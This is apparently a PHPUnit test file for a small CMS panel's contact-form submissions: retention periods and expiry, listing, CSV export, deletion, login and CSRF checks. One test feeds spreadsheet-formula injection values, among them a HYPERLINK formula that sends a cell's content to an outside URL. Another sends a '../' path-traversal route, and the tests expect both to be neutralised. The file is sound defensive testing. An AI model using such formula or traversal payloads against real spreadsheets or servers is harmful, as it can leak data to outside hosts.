<?php

declare(strict_types=1);

namespace Leporello\Tests;

use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

/**
 * Seam 2 on a faked clock: what the panel's API does with the submissions of the starter's kontakt
 * form. It lists and exports them, deletes them by hand, and any PHP request deletes them once
 * the retention period ends, which an editor can change.
 */
final class SubmissionsTest extends TestCase
{
    use SiteConfig;
    use SmtpSink;
    use FormVisitor;
    use FormClock;
    use SecondFactorLogin;
    use FirstAdmin;
    use PanelClient;
    use Webspace {
        setUp as private setUpWebspace;
        tearDown as private tearDownWebspace;
    }

    private const string KONTAKT = 'se_01MACDHR2T47RA0VJ0VT8G076K';
    private const string BEN = 'ben@backstube-moewe.test';
    private const string BENS_PASSWORD = 'Roggen und Dinkel 42';
    private const int DAY = 86400;

    /** When the first submission of a test arrives. */
    private const int RECEIVED_AT = self::SHOWN_AT + 20;

    private const array MESSAGE = ['name' => 'Ben Krause', 'email' => 'ben@example.org', 'telefon' => '', 'nachricht' => 'Gibt es Dinkelbrot?'];

    protected static function siteFixture(): string
    {
        return dirname(__DIR__) . '/starter';
    }

    protected function setUp(): void
    {
        $this->setUpWebspace();
    }

    protected function tearDown(): void
    {
        $this->stopMailbox();
        $this->tearDownWebspace();
    }

    public function testTheFirstRequestAfter30DaysDeletesASubmissionAndNoneBeforeDoes(): void
    {
        $this->receive(self::RECEIVED_AT);

        $this->clockAt(self::RECEIVED_AT + 30 * self::DAY - 1);
        self::assertSame(200, $this->get('/termine/')['status']);
        self::assertCount(1, $this->submissions('kontakt'), 'A second short of 30 days, it stays.');

        $this->clockAt(self::RECEIVED_AT + 30 * self::DAY);
        self::assertSame(200, $this->get('/termine/')['status']);
        self::assertSame([], $this->submissions('kontakt'), 'Any PHP request deletes it, on a Page without a form too.');
    }

    public function testChangingThePeriodChangesWhenSubmissionsAreDeleted(): void
    {
        $this->receive(self::RECEIVED_AT, 'Gast 1');
        $this->receive(self::RECEIVED_AT + 10 * self::DAY, 'Gast 2');
        $this->clockAt(self::RECEIVED_AT + 12 * self::DAY);
        $this->logInAsEditor();
        self::assertSame(30, $this->kontakt()['retentionDays'], 'The Schema\'s value is the default.');

        $changed = $this->api('PUT', 'forms/kontakt/retention', ['days' => 14]);
        self::assertSame(200, $changed['status'], $changed['body']);
        self::assertSame(14, $this->kontakt()['retentionDays']);
        self::assertSame(['Gast 1', 'Gast 2'], $this->names());

        $this->clockAt(self::RECEIVED_AT + 14 * self::DAY - 1);
        $this->get('/termine/');
        self::assertSame(['Gast 1', 'Gast 2'], $this->names());
        $this->clockAt(self::RECEIVED_AT + 14 * self::DAY);
        $this->get('/termine/');
        self::assertSame(['Gast 2'], $this->names());

        // A longer period keeps what the shorter one would have deleted.
        self::assertSame(200, $this->api('PUT', 'forms/kontakt/retention', ['days' => 60])['status']);
        $this->clockAt(self::RECEIVED_AT + 70 * self::DAY - 1);
        $this->get('/termine/');
        self::assertSame(['Gast 2'], $this->names());
        $this->clockAt(self::RECEIVED_AT + 70 * self::DAY);
        $this->get('/termine/');
        self::assertSame([], $this->names());
    }

    public function testAShorterPeriodDeletesWhatIsAlreadyOlderAtOnce(): void
    {
        $this->receive(self::RECEIVED_AT, 'Gast 1');
        $this->receive(self::RECEIVED_AT + 10 * self::DAY, 'Gast 2');
        $this->clockAt(self::RECEIVED_AT + 12 * self::DAY);
        $this->logInAsEditor();

        $changed = $this->api('PUT', 'forms/kontakt/retention', ['days' => 7]);

        self::assertSame(200, $changed['status'], $changed['body']);
        self::assertSame(['Gast 2'], $this->names());
        self::assertCount(1, self::listAt(self::firstForm($changed), 'submissions'), 'The answer shows what is left.');
    }

    /** @return iterable<string, array{mixed}> */
    public static function noPeriods(): iterable
    {
        yield 'no days' => [['days' => 0]];
        yield 'negative' => [['days' => -30]];
        yield 'over ten years' => [['days' => 3651]];
        yield 'a fraction' => [['days' => 1.5]];
        yield 'text' => [['days' => '14']];
        yield 'nothing' => [['other' => 14]];
    }

    #[DataProvider('noPeriods')]
    public function testAPeriodIsAWholeNumberOfDaysUpToTenYears(mixed $body): void
    {
        $this->receive(self::RECEIVED_AT);
        $this->logInAsEditor();

        $refused = $this->api('PUT', 'forms/kontakt/retention', $body);

        self::assertSame(400, $refused['status'], $refused['body']);
        self::assertSame(30, $this->kontakt()['retentionDays']);
    }

    public function testABrokenPeriodDeletesNothing(): void
    {
        $this->receive(self::RECEIVED_AT);
        file_put_contents("$this->site/storage/forms/kontakt/.retention.json", '{"days": ');

        $this->clockAt(self::RECEIVED_AT + 31 * self::DAY);

        self::assertSame(200, $this->get('/termine/')['status'], 'The Site keeps answering.');
        self::assertCount(1, $this->submissions('kontakt'));
        self::assertStringContainsString('storage/forms/kontakt/.retention.json', $this->serverLog());
    }

    public function testTheListShowsEachSubmissionNewestFirstAndWhetherItWasMailed(): void
    {
        $this->startMailbox();
        $this->receive(self::RECEIVED_AT, 'Gast 1');
        $this->mails(1);
        $this->configure(['limits' => ['mailsPerHour' => 1]]);
        $this->receive(self::RECEIVED_AT + 60, 'Gast 2');
        $this->logInAsEditor();

        $form = $this->kontakt();

        self::assertSame('Kontaktformular', $form['label']);
        [$second, $first] = self::listAt($form, 'submissions');
        self::assertIsArray($first);
        self::assertIsArray($second);
        self::assertSame([false, true], [$second['notified'], $first['notified']]);
        self::assertSame(['/', gmdate('Y-m-d\TH:i:s\Z', self::RECEIVED_AT)], [$first['path'], $first['receivedAt']]);
        self::assertSame([
            ['name' => 'name', 'label' => 'Name', 'type' => 'text', 'value' => 'Gast 1'],
            ['name' => 'email', 'label' => 'E-Mail', 'type' => 'email', 'value' => 'ben@example.org'],
            ['name' => 'telefon', 'label' => 'Telefon', 'type' => 'tel', 'value' => null],
            ['name' => 'nachricht', 'label' => 'Nachricht', 'type' => 'text', 'value' => 'Gibt es Dinkelbrot?'],
        ], $first['answers']);
    }

    public function testTheCsvOpensInGermanExcelAndNoValueRunsAsAFormula(): void
    {
        $formula = '=HYPERLINK("https://example.org/?"&A1;"Klick")';
        $this->receive(self::RECEIVED_AT, $formula, ['telefon' => '+49 431 123456', 'nachricht' => "@SUM(1)\nGrüße; \"bis bald\""]);
        $this->receive(self::RECEIVED_AT + 60, '-2+3', ['telefon' => '0431123456', 'nachricht' => 'Käse']);
        // A tab or a carriage return at the start can't come through the form, which trims, but Excel would skip it.
        $this->store('fs_01MZZZZZZZZZZZZZZZZZZZZZZZ', self::RECEIVED_AT + 120, ['name' => "\t=1+1", 'email' => "\r=1+1", 'telefon' => null, 'nachricht' => 'x']);
        $this->logInAsEditor();

        $export = $this->api('GET', 'forms/kontakt/export');

        self::assertSame(200, $export['status'], $export['body']);
        self::assertSame('text/csv; charset=utf-8', $export['headers']['content-type']);
        self::assertSame('no-store', $export['headers']['cache-control']);
        self::assertMatchesRegularExpression('/\Aattachment; filename="kontakt-\d{4}-\d{2}-\d{2}\.csv"\z/', $export['headers']['content-disposition']);
        $received = (new \DateTimeImmutable('@' . self::RECEIVED_AT))->setTimezone(new \DateTimeZone('Europe/Berlin'));
        $at = static fn (int $seconds): string => $received->modify("+$seconds seconds")->format('d.m.Y H:i');
        self::assertSame(
            "\u{FEFF}Eingegangen;Seite;Name;E-Mail;Telefon;Nachricht;Benachrichtigung\r\n"
            . "\"{$at(120)}\";/;\"'\t=1+1\";\"'\r=1+1\";;x;\"nicht gesendet\"\r\n"
            . "\"{$at(60)}\";/;'-2+3;ben@example.org;'0431123456;Käse;\"nicht gesendet\"\r\n"
            . "\"{$at(0)}\";/;\"'=HYPERLINK(\"\"https://example.org/?\"\"&A1;\"\"Klick\"\")\";ben@example.org;\"'+49 431 123456\";\"'@SUM(1)\nGrüße; \"\"bis bald\"\"\";\"nicht gesendet\"\r\n",
            $export['body'],
        );
    }

    public function testDeletingASubmissionByHandTakesItsFileAndIsSafeToRepeat(): void
    {
        $this->receive(self::RECEIVED_AT, 'Gast 1');
        $this->receive(self::RECEIVED_AT + 60, 'Gast 2');
        $this->logInAsEditor();
        $id = $this->submissions('kontakt')[0]['id'];
        self::assertIsString($id);

        $deleted = $this->api('DELETE', "forms/kontakt/submissions/$id");

        self::assertSame(200, $deleted['status'], $deleted['body']);
        self::assertCount(1, self::listAt(self::firstForm($deleted), 'submissions'));
        self::assertSame(['Gast 2'], $this->names());
        self::assertSame(200, $this->api('DELETE', "forms/kontakt/submissions/$id")['status'], 'A colleague may have deleted it already.');
        self::assertSame(['Gast 2'], $this->names());
    }

    public function testOnlyTheSitesFormsAndSubmissionsAreReachable(): void
    {
        $this->receive(self::RECEIVED_AT);
        $this->logInAsEditor();

        self::assertSame(404, $this->api('GET', 'forms/gibtsnicht/export')['status']);
        self::assertSame(404, $this->api('PUT', 'forms/gibtsnicht/retention', ['days' => 5])['status']);
        self::assertSame(400, $this->api('GET', 'forms/../export')['status']);
        self::assertSame(400, $this->api('DELETE', 'forms/kontakt/submissions/key')['status']);
        self::assertDirectoryDoesNotExist("$this->site/storage/forms/gibtsnicht");
    }

    public function testSubmissionsNeedAFinishedLoginAndEveryWriteItsCsrfToken(): void
    {
        $this->receive(self::RECEIVED_AT);
        $this->logInAsEditor();
        $id = $this->submissions('kontakt')[0]['id'];
        self::assertIsString($id);
        $session = ['Cookie' => $this->anna['cookie'], 'Content-Type' => 'application/json'];

        foreach (['forms', 'forms/kontakt/export'] as $route) {
            $refused = $this->get("/panel/api/$route");
            self::assertSame(401, $refused['status'], $route);
            self::assertStringNotContainsString('Ben Krause', $refused['body']);
        }
        self::assertSame(403, $this->request('DELETE', "/panel/api/forms/kontakt/submissions/$id", $session)['status']);
        self::assertSame(403, $this->request('PUT', '/panel/api/forms/kontakt/retention', $session, '{"days": 1}')['status']);
        self::assertCount(1, $this->submissions('kontakt'));

        // Anna is an admin, and her password alone is not a finished login.
        $half = $this->request('POST', '/panel/api/login', ['Content-Type' => 'application/json'], (string) json_encode(['email' => self::EMAIL, 'password' => self::PASSWORD]));
        self::assertSame(403, $this->get('/panel/api/forms', ['Cookie' => self::cookieOf($half)])['status']);
    }

    public function testSubmissionsOfAFormTheSchemaDroppedStayReachableAndStillExpire(): void
    {
        $this->receive(self::RECEIVED_AT);
        rename("$this->site/storage/forms/kontakt", "$this->site/storage/forms/anfrage");
        $this->logInAsEditor();

        $forms = self::listAt(self::body($this->api('GET', 'forms')), 'forms');

        self::assertSame(['kontakt', 'anfrage'], array_column($forms, 'name'));
        self::assertIsArray($forms[1]);
        $answers = self::listAt($forms[1], 'submissions')[0];
        self::assertIsArray($answers);
        self::assertIsArray($answers['answers']);
        self::assertContains(['name' => 'nachricht', 'label' => 'nachricht', 'type' => 'text', 'value' => 'Gibt es Dinkelbrot?'], $answers['answers']);
        $this->clockAt(self::RECEIVED_AT + 30 * self::DAY);
        $this->get('/termine/');
        self::assertSame([], $this->submissions('anfrage'));
    }

    public function testSubmissionsOfARenamedFormKeepThePeriodTheSchemaGaveIt(): void
    {
        $this->changeSchema(['->retention(30)' => '->retention(60)']);
        $this->receive(self::RECEIVED_AT);
        $this->renameForm();

        $this->dueAt(self::RECEIVED_AT + 60 * self::DAY - 1);
        self::assertCount(1, $this->submissions('kontakt'), 'A second short of its 60 days, it stays.');

        $this->dueAt(self::RECEIVED_AT + 60 * self::DAY);
        self::assertSame([], $this->submissions('kontakt'));
    }

    public function testSubmissionsOfARenamedFormWhosePeriodNothingRecordsWaitForAnEditor(): void
    {
        $this->receive(self::RECEIVED_AT);
        // A webspace whose Leporello did not remember the period yet, and whose update renames the form too.
        unlink("$this->site/storage/forms/kontakt/.schema-retention.json");
        $this->renameForm();

        $this->dueAt(self::RECEIVED_AT + 31 * self::DAY);

        self::assertCount(1, $this->submissions('kontakt'), 'It may be late to delete it, but not early.');
        $this->clockAt(self::RECEIVED_AT + 31 * self::DAY);
        $this->logInAsEditor();
        $forms = self::listAt(self::body($this->api('GET', 'forms')), 'forms');
        self::assertSame(['anfrage' => 30, 'kontakt' => 3650], array_column($forms, 'retentionDays', 'name'));
        self::assertSame(200, $this->api('PUT', 'forms/kontakt/retention', ['days' => 30])['status']);
        self::assertSame([], $this->submissions('kontakt'));
    }

    /**
     * A visitor's message that arrives at $time. No mailbox takes its notification unless a test starts one.
     *
     * @param array<string, string> $fields
     */
    private function receive(int $time, string $name = 'Ben Krause', array $fields = []): void
    {
        $this->clockAt($time - 20);
        $form = $this->showForm('/', self::KONTAKT);
        $this->clockAt($time);
        $sent = $this->sendForm('/', ['name' => $name] + $fields + $form + self::MESSAGE);
        self::assertSame(200, $sent['status'], $sent['body']);
    }

    /** @param array<string, string> $replace what the live release's Schema says instead */
    private function changeSchema(array $replace): void
    {
        $file = $this->release() . '/site/schema.php';
        $schema = (string) file_get_contents($file);
        foreach ($replace as $search => $by) {
            self::assertStringContainsString($search, $schema);
            $schema = str_replace($search, $by, $schema);
        }
        file_put_contents($file, $schema);
    }

    /** The Schema calls the kontakt form anfrage from now on. */
    private function renameForm(): void
    {
        $this->changeSchema(["Form::make('kontakt'" => "Form::make('anfrage'", "->form('kontakt')" => "->form('anfrage')"]);
    }

    /** Runs the cron tick's command with the clock at $time. */
    private function dueAt(int $time): void
    {
        [$exitCode, $stdout, $stderr] = $this->leporello(['due'], ['LEPORELLO_TEST_NOW' => gmdate('c', $time)]);
        self::assertSame(0, $exitCode, $stdout . $stderr);
    }

    /** @param array<string, ?string> $fields */
    private function store(string $id, int $time, array $fields): void
    {
        file_put_contents("$this->site/storage/forms/kontakt/$id.json", json_encode([
            'id' => $id, 'form' => 'kontakt', 'path' => '/', 'receivedAt' => gmdate('Y-m-d\TH:i:s\Z', $time), 'fields' => $fields, 'notified' => false,
        ], JSON_THROW_ON_ERROR));
    }

    /** Ben, a client's editor, logs in; api() speaks for them from here on. */
    private function logInAsEditor(): void
    {
        $this->createFirstAdmin(self::EMAIL, self::PASSWORD);
        $this->anna = $this->logIn();
        $invited = $this->api('POST', 'accounts', ['email' => self::BEN]);
        self::assertSame(201, $invited['status'], $invited['body']);
        $link = self::body($invited)['link'];
        self::assertIsArray($link);
        $login = $this->request('POST', '/panel/api/password', ['Content-Type' => 'application/json'], (string) json_encode(['token' => $link['token'], 'password' => self::BENS_PASSWORD]));
        self::assertSame(200, $login['status'], $login['body']);
        $this->anna = ['cookie' => self::cookieOf($login), 'csrf' => self::stringAt(self::body($login), 'csrf')];
    }

    /** @return array<mixed> the kontakt form as the panel lists it */
    private function kontakt(): array
    {
        return self::firstForm($this->api('GET', 'forms'));
    }

    /**
     * @param array{status: int, headers: array<string, string>, body: string} $answer
     * @return array<mixed> the first form in the answer
     */
    private static function firstForm(array $answer): array
    {
        self::assertSame(200, $answer['status'], $answer['body']);
        $form = self::listAt(self::body($answer), 'forms')[0];
        self::assertIsArray($form);

        return $form;
    }

    /**
     * @param array<mixed> $value
     * @return list<mixed>
     */
    private static function listAt(array $value, string $key): array
    {
        self::assertIsArray($value[$key]);

        return array_values($value[$key]);
    }

    /** @return list<mixed> who sent the stored submissions, oldest first */
    private function names(): array
    {
        return array_map(static fn (array $submission): mixed => is_array($submission['fields']) ? $submission['fields']['name'] : null, $this->submissions('kontakt'));
    }
}
